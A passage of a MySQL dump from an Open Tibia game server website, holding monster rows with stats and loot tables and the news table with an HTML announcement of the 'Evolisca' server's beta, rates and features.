'[{\"id\":\"2160\",\"count\":\"70\",\"chance\":\"35000\"},{\"id\":\"2157\",\"count\":\"2\",\"chance\":\"4000\"},{\"id\":\"40407\",\"count\":\"3\",\"chance\":\"3000\"},{\"id\":\"46288\",\"count\":\"1\",\"chance\":\"6000\"},{\"id\":\"25376\",\"count\":\"2\",\"chance\":\"2000\"},{\"id\":\"41120\",\"count\":\"1\",\"chance\":\"5000\"},{\"id\":\"41048\",\"count\":\"1\",\"chance\":\"3000\"},{\"id\":\"42422\",\"count\":\"1\",\"chance\":\"250\"},{\"id\":\"25380\",\"count\":\"1\",\"chance\":\"2500\"}]', NULL),
(13183, 0, 'Shaburak Demon', 0, 450000, 110000, 65, 0, '[]', '[]', NULL, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 'fire', '[]', NULL),
(13184, 0, 'Shaburak Lord', 0, 450000, 110000, 78, 0, '[]', '[]', NULL, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 'fire', '[]', NULL),
(13185, 0, 'Shaburak Prince', 0, 450000, 110000, 115, 0, '[]', '[]', NULL, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 'fire', '[]', NULL),
(13186, 0, 'Shadow Shaman', 0, 200000, 800000, 78, 0, '[]', '[]', NULL, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 'blood', '[{\"id\":\"2160\",\"count\":\"100\",\"chance\":\"35000\"},{\"id\":\"2157\",\"count\":\"5\",\"chance\":\"8000\"},{\"id\":\"40407\",\"count\":\"5\",\"chance\":\"6000\"},{\"id\":\"18448\",\"count\":\"1\",\"chance\":\"1000\"},{\"id\":\"25376\",\"count\":\"3\",\"chance\":\"5000\"},{\"id\":\"41048\",\"count\":\"1\",\"chance\":\"4000\"},{\"id\":\"42422\",\"count\":\"1\",\"chance\":\"1000\"},{\"id\":\"25380\",\"count\":\"1\",\"chance\":\"2000\"},{\"id\":\"45741\",\"count\":\"1\",\"chance\":\"2000\"}]', NULL),
(13187, 0, 'Frost Drake', 0, 620000, 200000, 165, 0, '[]', '[]', NULL, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 'blood', '[]', NULL),
(13188, 0, 'Frost Servant', 0, 620000, 220000, 190, 0, '[]', '[]', NULL, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 'blood', '[]', NULL),
(13189, 0, 'Frost Soul', 0, 620000, 180000, 190, 0, '[]', '[]', NULL, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 'blood', '[]', NULL),
(13190, 0, 'Shadow Priest', 0, 700000, 2100000, 190, 0, '[]', '[\"lifedrain\",\"paralyze\",\"outfit\",\"drunk\",\"invisible\"]', NULL, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 'blood', '[{\"id\":\"2160\",\"count\":\"100\",\"chance\":\"100000\"},{\"id\":\"2157\",\"count\":\"5\",\"chance\":\"100000\"},{\"id\":\"40407\",\"count\":\"10\",\"chance\":\"100000\"},{\"id\":\"25376\",\"count\":\"6\",\"chance\":\"6000\"},{\"id\":\"41048\",\"count\":1,\"chance\":\"7000\"},{\"id\":\"25380\",\"count\":1,\"chance\":\"4000\"},{\"id\":\"42422\",\"count\":\"1\",\"chance\":\"1000\"},{\"id\":\"40427;43468\",\"count\":1,\"chance\":\"7000\"}]', NULL),
(13191, 0, 'Dragon Tamer', 0, 830000, 400000, 165, 0, '[]', '[]', NULL, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 'blood', '[]', NULL),
(13192, 0, 'Slaved Dragon', 0, 830000, 400000, 190, 0, '[]', '[]', NULL, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 'blood', '[]', NULL),
(13193, 0, 'Toothless', 0, 830000, 400000, 190, 0, '[]', '[]', NULL, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 'blood', '[]', NULL),
(13194, 0, 'Despor', 0, 1000000, 4100000, 190, 0, '[]', '[\"lifedrain\",\"paralyze\",\"outfit\",\"drunk\",\"invisible\"]', NULL, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 'blood', '[{\"id\":\"2160\",\"count\":\"100\",\"chance\":\"100000\"},{\"id\":\"2157\",\"count\":\"5\",\"chance\":\"100000\"},{\"id\":\"40407\",\"count\":\"10\",\"chance\":\"100000\"},{\"id\":\"25376\",\"count\":\"6\",\"chance\":\"6000\"},{\"id\":\"41048\",\"count\":\"5\",\"chance\":\"7000\"},{\"id\":\"25380\",\"count\":\"5\",\"chance\":\"4000\"},{\"id\":\"42422\",\"count\":\"1\",\"chance\":\"2000\"},{\"id\":\"45933;29033\",\"count\":1,\"chance\":\"2000\"}]', NULL),
(13195, 0, 'Forest Fury', 0, 1000000, 600000, 165, 0, '[]', '[]', NULL, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 'blood', '[]', NULL),
(13196, 0, 'Leaf Golem', 0, 1000000, 600000, 165, 0, '[]', '[]', NULL, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 'undead', '[]', NULL),
(13197, 0, 'Wilting Leaf Golem', 0, 1000000, 600000, 165, 0, '[]', '[]', NULL, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 'blood', '[]', NULL),
(13198, 0, 'Deathstrike', 0, 0, 5500000, 190, 0, '[]', '[\"lifedrain\",\"paralyze\",\"outfit\",\"drunk\",\"invisible\"]', NULL, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 'blood', '[{\"id\":\"2160\",\"count\":\"100\",\"chance\":\"100000\"},{\"id\":\"2157\",\"count\":\"5\",\"chance\":\"100000\"},{\"id\":\"40407\",\"count\":\"10\",\"chance\":\"100000\"},{\"id\":\"25376\",\"count\":\"6\",\"chance\":\"6000\"},{\"id\":\"41048\",\"count\":\"5\",\"chance\":\"7000\"},{\"id\":\"25380\",\"count\":\"5\",\"chance\":\"4000\"},{\"id\":\"42422\",\"count\":\"1\",\"chance\":\"2000\"},{\"id\":\"40866;45754;45757;41270\",\"count\":1,\"chance\":\"7000\"}]', NULL),
(13199, 0, 'Blue Efreet', 0, 1500000, 800000, 215, 0, '[]', '[]', NULL, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 'blood', '[]', NULL),
(13200, 0, 'Green Efreet', 0, 1500000, 800000, 165, 0, '[]', '[]', NULL, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 'undead', '[]', NULL),
(13201, 0, 'Red Efreet', 0, 1500000, 800000, 165, 0, '[]', '[]', NULL, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 'blood', '[]', NULL),
(13202, 0, 'Pyrelash', 0, 3500000, 9500000, 190, 0, '[]', '[\"lifedrain\",\"paralyze\",\"outfit\",\"drunk\",\"invisible\"]', NULL, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 'blood', '[{\"id\":\"2160\",\"count\":\"100\",\"chance\":\"100000\"},{\"id\":\"2157\",\"count\":\"5\",\"chance\":\"100000\"},{\"id\":\"40407\",\"count\":\"10\",\"chance\":\"100000\"},{\"id\":\"25376\",\"count\":\"8\",\"chance\":\"6000\"},{\"id\":\"41048\",\"count\":\"5\",\"chance\":\"7000\"},{\"id\":\"25380\",\"count\":\"5\",\"chance\":\"4000\"},{\"id\":\"42422\",\"count\":\"1\",\"chance\":\"2000\"},{\"id\":\"10503;10133;11115;10136;10124\",\"count\":1,\"chance\":\"7000\"}]', NULL),
(13203, 0, 'Acolyte of the Cult', 0, 1900000, 950000, 215, 0, '[\"Praise the voodoo!\",\"Power to the cult!\",\"Feel the power of the cult!\"]', '[\"invisible\"]', NULL, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 'blood', '[]', NULL),
(13204, 0, 'Adept of the Cult', 0, 1900000, 950000, 215, 0, '[\"Feel the power of the cult!\",\"Praise the voodoo!\",\"Power to the cult!\"]', '[\"invisible\"]', NULL, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 'blood', '[]', NULL),
(13205, 0, 'Novice of the Cult', 0, 1900000, 950000, 215, 0, '[\"Fear us!\",\"You will not tell anyone what you have seen!\",\"Your curiosity will be punished!\"]', '[]', NULL, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 'blood', '[]', NULL),
(13206, 0, 'Cult Enforcer', 0, 3900000, 10500000, 190, 0, '[\"No one will stop us!\"]', '[\"invisible\"]', NULL, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 'blood', '[{\"id\":\"2160\",\"count\":\"100\",\"chance\":\"100000\"},{\"id\":\"2157\",\"count\":\"5\",\"chance\":\"100000\"},{\"id\":\"40407\",\"count\":\"10\",\"chance\":\"100000\"},{\"id\":\"25376\",\"count\":\"8\",\"chance\":\"6000\"},{\"id\":\"41048\",\"count\":\"5\",\"chance\":\"7000\"},{\"id\":\"25380\",\"count\":\"5\",\"chance\":\"4000\"},{\"id\":\"42422\",\"count\":\"1\",\"chance\":\"2000\"},{\"id\":\"36407;32014\",\"count\":1,\"chance\":\"7000\"}]', NULL),
(13207, 0, 'Minotaur Wizard', 0, 2500000, 3500000, 215, 0, '[\"Learrn tha secrret uf deathhh!\",\"Kaplar!\"]', '[\"invisible\"]', NULL, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 'blood', '[]', NULL),
(13208, 0, 'Minotaur Crusader', 0, 2500000, 3500000, 215, 0, '[\"Kirll Karrrl!\",\"Kaplar!\"]', '[\"invisible\"]', NULL, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 'blood', '[]', NULL),
(13209, 0, 'Minotaur Marksman', 0, 2500000, 3500000, 215, 0, '[\"Ruan Wihmpy!\",\"Kaplar!\"]', '[]', NULL, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 'blood', '[]', NULL),
(13210, 0, 'Horns of Doom', 0, 5900000, 18500000, 190, 0, '[]', '[\"invisible\"]', NULL, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 'blood', '[{\"id\":\"2160\",\"count\":\"100\",\"chance\":\"100000\"},{\"id\":\"2157\",\"count\":\"5\",\"chance\":\"100000\"},{\"id\":\"40407\",\"count\":\"10\",\"chance\":\"100000\"},{\"id\":\"25376\",\"count\":\"8\",\"chance\":\"6000\"},{\"id\":\"41048\",\"count\":\"5\",\"chance\":\"7000\"},{\"id\":\"25380\",\"count\":\"5\",\"chance\":\"4000\"},{\"id\":\"42422\",\"count\":\"1\",\"chance\":\"2000\"},{\"id\":\"36407;32014\",\"count\":1,\"chance\":\"7000\"}]', NULL),
(13211, 0, 'Emberflare', 0, 20000000, 15000000, 280, 0, '[\"Munch munch munch!\"]', '[\"lifedrain\",\"paralyze\",\"invisible\"]', NULL, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 'blood', '[]', NULL),
(13212, 0, 'Orshabaal', 0, 80000000, 20000000, 240, 1, '[\"PRAISED BE MY MASTERS, THE RUTHLESS SEVEN!\",\"YOU ARE DOOMED!\",\"ORSHABAAL IS BACK!\",\"Be prepared for the day my masters will come for you!\",\"SOULS FOR ORSHABAAL!\"]', '[\"lifedrain\",\"paralyze\",\"invisible\"]', NULL, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 'fire', '[]', NULL),
(13213, 0, 'Ferumbras', 0, 80000000, 20000000, 240, 1, '[\"NOONE WILL STOP ME THIS TIME!\",\"THE POWER IS MINE!\"]', '[\"lifedrain\",\"paralyze\",\"outfit\",\"drunk\",\"invisible\"]', NULL, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 'venom', '[]', NULL),
(13214, 0, 'Dreadflame', 0, 100000000, 99000000, 240, 1, '[\"The smell of fear follows you.\",\"Your soul will burn.\"]', '[\"lifedrain\",\"paralyze\",\"outfit\",\"drunk\",\"invisible\"]', NULL, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 'blood', '[]', NULL),
(13215, 0, 'Bazir', 0, 500000000, 300000000, 280, 1, '[\"COME HERE! FREE ITEMS FOR EVERYONE!\",\"BOW TO THE POWER OF THE RUTHLESS SEVEN!\",\"Slay your friends and I will spare you!\",\"DON\'T BE AFRAID! I AM COMING IN PEACE!\"]', '[\"lifedrain\",\"paralyze\",\"outfit\",\"drunk\"]', NULL, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 'fire', '[]', NULL),
(13216, 0, 'Flamewrath', 0, 500000000, 400000000, 280, 0, '[\"COME HERE! FREE ITEMS FOR EVERYONE!\",\"BOW TO THE POWER OF THE RUTHLESS SEVEN!\",\"Slay your friends and I will spare you!\",\"DON\'T BE AFRAID! I AM COMING IN PEACE!\"]', '[\"lifedrain\",\"paralyze\",\"outfit\",\"drunk\"]', NULL, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 'fire', '[]', NULL),
(13217, 0, 'Gorvash', 0, 3000000, 800000000, 330, 0, '[\"COME HERE! FREE ITEMS FOR EVERYONE!\",\"BOW TO THE POWER OF THE RUTHLESS SEVEN!\",\"Slay your friends and I will spare you!\",\"DON\'T BE AFRAID! I AM COMING IN PEACE!\"]', '[\"lifedrain\",\"paralyze\",\"outfit\",\"drunk\"]', NULL, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 'fire', '[]', NULL),
(13218, 0, 'Crystal Wolf', 0, 20000000, 15000000, 280, 0, '[]', '[\"lifedrain\",\"paralyze\",\"invisible\"]', NULL, 0, 1, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 'blood', '[{\"id\":\"13536\",\"count\":\"1\",\"chance\":\"100000\"}]', NULL),
(13219, 0, 'Rot Elemental', 0, 450000, 200000, 215, 0, '[]', '[\"lifedrain\",\"paralyze\",\"outfit\",\"drunk\",\"invisible\"]', NULL, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 'venom', '[{\"id\":\"2160\",\"count\":\"20\",\"chance\":\"43750\"},{\"id\":\"2148\",\"count\":\"80\",\"chance\":\"43750\"},{\"id\":\"2148\",\"count\":\"75\",\"chance\":\"43750\"},{\"id\":\"2152\",\"count\":\"50\",\"chance\":\"65000\"},{\"id\":\"8888;2500;2472;8885;8884\",\"count\":1,\"chance\":\"2000\"},{\"id\":\"3983;2495;2469;7894\",\"count\":1,\"chance\":\"3500\"},{\"id\":\"5462;2644;11118;11240\",\"count\":1,\"chance\":\"1500\"},{\"id\":\"2537;2514;2499\",\"count\":1,\"chance\":\"2500\"},{\"id\":\"40407\",\"count\":1,\"chance\":\"300\"}]', NULL),
(13220, 0, 'Glooth Golem', 0, 450000, 200000, 215, 0, '[]', '[\"lifedrain\",\"paralyze\",\"outfit\",\"drunk\",\"invisible\"]', NULL, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 'venom', '[{\"id\":\"2160\",\"count\":\"20\",\"chance\":\"43750\"},{\"id\":\"2148\",\"count\":\"80\",\"chance\":\"43750\"},{\"id\":\"2148\",\"count\":\"75\",\"chance\":\"43750\"},{\"id\":\"2152\",\"count\":\"50\",\"chance\":\"65000\"},{\"id\":\"8888;2500;2472;8885;8884\",\"count\":1,\"chance\":\"2000\"},{\"id\":\"3983;2495;2469;7894\",\"count\":1,\"chance\":\"3500\"},{\"id\":\"5462;2644;11118;11240\",\"count\":1,\"chance\":\"1500\"},{\"id\":\"2537;2514;2499\",\"count\":1,\"chance\":\"2500\"},{\"id\":\"40407\",\"count\":1,\"chance\":\"300\"}]', NULL),
(13221, 0, 'Glooth Anemone', 0, 450000, 200000, 215, 0, '[]', '[\"lifedrain\",\"paralyze\",\"outfit\",\"drunk\",\"invisible\"]', NULL, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 'venom', '[{\"id\":\"2160\",\"count\":\"20\",\"chance\":\"43750\"},{\"id\":\"2148\",\"count\":\"80\",\"chance\":\"43750\"},{\"id\":\"2148\",\"count\":\"75\",\"chance\":\"43750\"},{\"id\":\"2152\",\"count\":\"50\",\"chance\":\"65000\"},{\"id\":\"8888;2500;2472;8885;8884\",\"count\":1,\"chance\":\"2000\"},{\"id\":\"3983;2495;2469;7894\",\"count\":1,\"chance\":\"3500\"},{\"id\":\"5462;2644;11118;11240\",\"count\":1,\"chance\":\"1500\"},{\"id\":\"2537;2514;2499\",\"count\":1,\"chance\":\"2500\"},{\"id\":\"40407\",\"count\":1,\"chance\":\"300\"}]', NULL),
(13222, 0, 'Blood Beast', 0, 450000, 200000, 215, 0, '[]', '[\"lifedrain\",\"paralyze\",\"outfit\",\"drunk\",\"invisible\"]', NULL, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 'venom', '[{\"id\":\"2160\",\"count\":\"20\",\"chance\":\"43750\"},{\"id\":\"2148\",\"count\":\"80\",\"chance\":\"43750\"},{\"id\":\"2148\",\"count\":\"75\",\"chance\":\"43750\"},{\"id\":\"2152\",\"count\":\"50\",\"chance\":\"65000\"},{\"id\":\"8888;2500;2472;8885;8884\",\"count\":1,\"chance\":\"2000\"},{\"id\":\"3983;2495;2469;7894\",\"count\":1,\"chance\":\"3500\"},{\"id\":\"5462;2644;11118;11240\",\"count\":1,\"chance\":\"1500\"},{\"id\":\"2537;2514;2499\",\"count\":1,\"chance\":\"2500\"},{\"id\":\"40407\",\"count\":1,\"chance\":\"300\"}]', NULL);

-- --------------------------------------------------------

--
-- Table structure for table `myaac_news`
--

CREATE TABLE `myaac_news` (
  `id` int(11) NOT NULL,
  `title` varchar(100) NOT NULL,
  `body` text NOT NULL,
  `type` tinyint(1) NOT NULL DEFAULT 0 COMMENT '1 - news, 2 - ticker, 3 - article',
  `date` int(11) NOT NULL DEFAULT 0,
  `category` tinyint(1) NOT NULL DEFAULT 0,
  `player_id` int(11) NOT NULL DEFAULT 0,
  `last_modified_by` int(11) NOT NULL DEFAULT 0,
  `last_modified_date` int(11) NOT NULL DEFAULT 0,
  `comments` varchar(50) NOT NULL DEFAULT '',
  `article_text` varchar(300) NOT NULL DEFAULT '',
  `article_image` varchar(100) NOT NULL DEFAULT '',
  `hidden` tinyint(1) NOT NULL DEFAULT 0
) ENGINE=InnoDB DEFAULT CHARSET=utf8mb3 COLLATE=utf8mb3_general_ci;

--
-- Dumping data for table `myaac_news`
--

INSERT INTO `myaac_news` (`id`, `title`, `body`, `type`, `date`, `category`, `player_id`, `last_modified_by`, `last_modified_date`, `comments`, `article_text`, `article_image`, `hidden`) VALUES
(50, 'Hello tickets!', 'https://my-aac.org', 2, 1697707832, 4, 6463, 0, 0, '', '', '', 0),
(51, 'Evolisca Is Coming!', '<div style=\"box-sizing: border-box; margin-top: 0px; color: #141414; font-family: \'Segoe UI\', \'Helvetica Neue\', Helvetica, Roboto, Oxygen, Ubuntu, Cantarell, \'Fira Sans\', \'Droid Sans\', sans-serif; font-size: 15px; text-align: center;\"><span style=\"color: #ffffff;\"><a style=\"box-sizing: border-box; color: #ffffff;\" href=\"https://otland.net/attachments/2023120705574345-png.80624/\" target=\"_blank\" rel=\"noopener\"><img class=\"bbImage \" style=\"box-sizing: border-box; border-style: none; max-width: 100%; height: auto;\" title=\"2023120705574345.png\" src=\"https://static3.otland.net/d/attachments/72/72194-ad4d26955baa836bfc238c8e540cdc84.jpg\" alt=\"2023120705574345.png\" width=\"250\" height=\"250\" /></a></span><br style=\"box-sizing: border-box;\" /><br style=\"box-sizing: border-box;\" /><span style=\"color: #ffffff;\">Welcome to a one-of-a-kind Tibia OT (Evolisca) server, meticulously crafted from scratch to offer you an unparalleled gaming experience. This custom-made server has been painstakingly designed with a plethora of unique features, including mesmerizing bosses, captivating gameplay, and a wide array of custom spells, ensuring hours of endless excitement for every adventurer, a dedicated team of skilled developers and administrators tirelessly work to ensure that Evolisca remains a haven of seamless gameplay and exhilarating challenges. Regular updates and bug fixes keep the server fresh and dynamic, while a diligent community management team fosters a warm and inclusive environment for all players.</span><br style=\"box-sizing: border-box;\" /><br style=\"box-sizing: border-box;\" /><span style=\"box-sizing: border-box; font-size: 18px; color: #ffffff;\"><span style=\"box-sizing: border-box; font-weight: bold;\"><span style=\"box-sizing: border-box; font-family: verdana;\"><span style=\"box-sizing: border-box;\">Beta Start Time:</span></span>&nbsp;<span style=\"box-sizing: border-box;\">21/12/2023 6 PM GMT +2</span></span></span><br style=\"box-sizing: border-box;\" /><br style=\"box-sizing: border-box;\" /><span style=\"color: #ffffff;\">\"</span>\r\n<div class=\"bbMediaWrapper\" style=\"box-sizing: border-box; width: 560px; max-width: 100%; margin: 0px auto;\" data-media-site-id=\"youtube\" data-media-key=\"eouwk6IxLUI\">\r\n<div class=\"bbMediaWrapper-inner\" style=\"box-sizing: border-box; position: relative; padding-bottom: 315px; height: 0px;\"><iframe style=\"box-sizing: border-box; position: absolute; top: 0px; left: 0px; width: 560px; height: 315px;\" src=\"https://www.youtube.com/embed/eouwk6IxLUI?wmode=opaque\" width=\"560\" height=\"315\" frameborder=\"0\" allowfullscreen=\"allowfullscreen\"></iframe></div>\r\n</div>\r\n<span style=\"color: #ffffff;\">\"​</span></div>\r\n<p><br style=\"box-sizing: border-box; color: #141414; font-family: \'Segoe UI\', \'Helvetica Neue\', Helvetica, Roboto, Oxygen, Ubuntu, Cantarell, \'Fira Sans\', \'Droid Sans\', sans-serif; font-size: 15px;\" /><br style=\"box-sizing: border-box; color: #141414; font-family: \'Segoe UI\', \'Helvetica Neue\', Helvetica, Roboto, Oxygen, Ubuntu, Cantarell, \'Fira Sans\', \'Droid Sans\', sans-serif; font-size: 15px;\" /><br style=\"box-sizing: border-box; color: #141414; font-family: \'Segoe UI\', \'Helvetica Neue\', Helvetica, Roboto, Oxygen, Ubuntu, Cantarell, \'Fira Sans\', \'Droid Sans\', sans-serif; font-size: 15px;\" /><br style=\"box-sizing: border-box; color: #141414; font-family: \'Segoe UI\', \'Helvetica Neue\', Helvetica, Roboto, Oxygen, Ubuntu, Cantarell, \'Fira Sans\', \'Droid Sans\', sans-serif; font-size: 15px;\" /></p>\r\n<div style=\"box-sizing: border-box; color: #141414; font-family: \'Segoe UI\', \'Helvetica Neue\', Helvetica, Roboto, Oxygen, Ubuntu, Cantarell, \'Fira Sans\', \'Droid Sans\', sans-serif; font-size: 15px; text-align: center;\"><span style=\"color: #ffffff;\"><span style=\"box-sizing: border-box; font-weight: bold;\"><span style=\"box-sizing: border-box; font-size: 18px;\">Server Info:</span><br style=\"box-sizing: border-box;\" />IP:&nbsp;</span><a class=\"link link--external\" style=\"box-sizing: border-box; color: #ffffff;\" href=\"../\" target=\"_blank\" rel=\"nofollow ugc noopener\" data-proxy-href=\"/proxy.php?link=http%3A%2F%2Fevolisca.online%2F&amp;hash=b2ef5462478aaf5319e2fab2c47291b8\"><span style=\"box-sizing: border-box; font-weight: bold;\">Evolisca.online</span></a></span><br style=\"box-sizing: border-box;\" /><span style=\"box-sizing: border-box; font-weight: bold; color: #ffffff;\">Discord:&nbsp;<a class=\"link link--external\" style=\"box-sizing: border-box; color: #ffffff;\" href=\"https://discord.gg/Y52aMdpM5A\" target=\"_blank\" rel=\"nofollow ugc noopener\" data-proxy-href=\"/proxy.php?link=https%3A%2F%2Fdiscord.gg%2FY52aMdpM5A&amp;hash=2fd1e384123723ed5854b5b4c6707ee3\">Evolisca-Discord</a><br style=\"box-sizing: border-box;\" />Host: Germany<br style=\"box-sizing: border-box;\" />Client: 8.60 (Custom)<br style=\"box-sizing: border-box;\" />Online: 24/7<br style=\"box-sizing: border-box;\" />World type: OPEN (Protection level: 200)<br style=\"box-sizing: border-box;\" />House rent: disabled. Houses with inactive owners are cleaned after 10 days.<br style=\"box-sizing: border-box;\" />Exp Rates: x1 (Stages)<br style=\"box-sizing: border-box;\" />Magic Level: x5<br style=\"box-sizing: border-box;\" />Skills: x10<br style=\"box-sizing: border-box;\" />Loot: x1<br style=\"box-sizing: border-box;\" />Spawn: x1<br style=\"box-sizing: border-box;\" />Hunting Duration: 1 min<br style=\"box-sizing: border-box;\" />Houses: 400 level<br style=\"box-sizing: border-box;\" />Guilds: 200 level (Created via website)<br style=\"box-sizing: border-box;\" />Skull system:<br style=\"box-sizing: border-box;\" />PZ Lock: 1 min<br style=\"box-sizing: border-box;\" />White Skull Time: 1 min<br style=\"box-sizing: border-box;\" />Red skull length: 1 day<br style=\"box-sizing: border-box;\" /><br style=\"box-sizing: border-box;\" /><br style=\"box-sizing: border-box;\" />Furthermore, we will now present to you a selection of the server\'s exceptional features and mechanics:<br style=\"box-sizing: border-box;\" />Dungeons:</span><br style=\"box-sizing: border-box;\" /><span style=\"color: #ffffff;\">Each player is granted a daily allocation of 3 dungeons, which increases to 4 dungeons for those with a golden account. Our server features 5 distinct dungeon levels: 100, 200, 600, 1200, and 1500, with plans for future additions. Each dungeon offers unique rewards and presents a formidable boss encounter.</span><br style=\"box-sizing: border-box;\" /><br style=\"box-sizing: border-box;\" /><span style=\"color: #ffffff;\">To enhance your dungeon experience, you can utilize dungeon tokens to acquire valuable items from the designated Dungeon NPC. It\'s a currency specifically dedicated to rewarding your efforts within the dungeons.</span><br style=\"box-sizing: border-box;\" /><br style=\"box-sizing: border-box;\" /><span style=\"color: #ffffff;\">Please note that all dungeon charges will reset at the stroke of midnight, aligning with the server\'s time zone. This ensures that you have fresh opportunities to embark on thrilling dungeon adventures each day.</span><br style=\"box-sizing: border-box;\" /><br style=\"box-sizing: border-box;\" /><span style=\"color: #ffffff;\"><a style=\"box-sizing: border-box; color: #ffffff;\" href=\"https://otland.net/attachments/dung-png.80632/\" target=\"_blank\" rel=\"noopener\"><img class=\"bbImage \" style=\"box-sizing: border-box; border-style: none; max-width: 100%; height: auto;\" title=\"dung.png\" src=\"https://static3.otland.net/d/attachments/72/72202-c7b4f1bebc3c3aa2216125485162384c.jpg\" alt=\"dung.png\" width=\"352\" height=\"250\" /></a></span><br style=\"box-sizing: border-box;\" /><br style=\"box-sizing: border-box;\" /><span style=\"box-sizing: border-box; font-weight: bold; color: #ffffff;\">Task System:</span><br style=\"box-sizing: border-box;\" /><span style=\"color: #ffffff;\">As you progress and achieve higher levels, additional tasks will become available to you. It\'s important to note that all tasks are reset daily at 00:00 server time, ensuring a fresh set of challenges each day.</span><br style=\"box-sizing: border-box;\" /><br style=\"box-sizing: border-box;\" /><span style=\"color: #ffffff;\">Engaging in tasks grants you the opportunity to battle formidable bosses. While not all tasks are obligatory, tasks starting from level 200 and above offer valuable points upon completion. Accumulating these points allows you to obtain boss permissions from the comprehensive boss list, expanding your opportunities to engage in thrilling boss encounters.</span><br style=\"box-sizing: border-box;\" /><br style=\"box-sizing: border-box;\" /><span style=\"color: #ffffff;\"><a style=\"box-sizing: border-box; color: #ffffff;\" href=\"https://otland.net/attachments/task11-png.80635/\" target=\"_blank\" rel=\"noopener\"><img class=\"bbImage \" style=\"box-sizing: border-box; border-style: none; max-width: 100%; height: auto;\" title=\"task11.png\" src=\"https://static3.otland.net/d/attachments/72/72205-b22ecc684e985f0dfb3b68d423e39ef8.jpg\" alt=\"task11.png\" width=\"331\" height=\"250\" /></a></span><br style=\"box-sizing: border-box;\" /><br style=\"box-sizing: border-box;\" /><span style=\"color: #ffffff;\"><a style=\"box-sizing: border-box; color: #ffffff;\" href=\"https://otland.net/attachments/task12-jpg.80634/\" target=\"_blank\" rel=\"noopener\"><img class=\"bbImage \" style=\"box-sizing: border-box; border-style: none; max-width: 100%; height: auto;\" title=\"task12.jpg\" src=\"https://static3.otland.net/d/attachments/72/72204-27ea416d6ee1bd4f383bb1842e63eeac.jpg\" alt=\"task12.jpg\" width=\"296\" height=\"250\" /></a></span><br style=\"box-sizing: border-box;\" /><br style=\"box-sizing: border-box;\" /><br style=\"box-sizing: border-box;\" /><span style=\"box-sizing: border-box; font-weight: bold; color: #ffffff;\">Cursed Chests:</span><br style=\"box-sizing: border-box;\" /><span style=\"color: #ffffff;\">Introducing a novel form of treasure, the Cursed Chests materialize upon vanquishing a monster. Exclusive to the player who successfully defeated the monster, these chests hold incredible potential. Encountering a Cursed Chest involves overcoming 5 challenging waves, but the rewards are well worth the effort.</span><br style=\"box-sizing: border-box;\" /><br style=\"box-sizing: border-box;\" /><span style=\"color: #ffffff;\">Upon conquering the waves, the Cursed Chest unveils its bountiful contents, which include star coins, currency, rare dolls, outfits, and mounts.</span><br style=\"box-sizing: border-box;\" /><br style=\"box-sizing: border-box;\" /><span style=\"color: #ffffff;\"><a style=\"box-sizing: border-box; color: #ffffff;\" href=\"https://otland.net/attachments/treasyre-jpg.80637/\" target=\"_blank\" rel=\"noopener\"><img class=\"bbImage \" style=\"box-sizing: border-box; border-style: none; max-width: 100%; height: auto;\" title=\"treasyre.jpg\" src=\"https://static3.otland.net/d/attachments/72/72207-35b0dc1913c4ce34c286c92f724c82d6.jpg\" alt=\"treasyre.jpg\" width=\"428\" height=\"250\" /></a></span><br style=\"box-sizing: border-box;\" /><br style=\"box-sizing: border-box;\" /><span style=\"box-sizing: border-box; font-weight: bold; color: #ffffff;\">Monster Orbs:</span><br 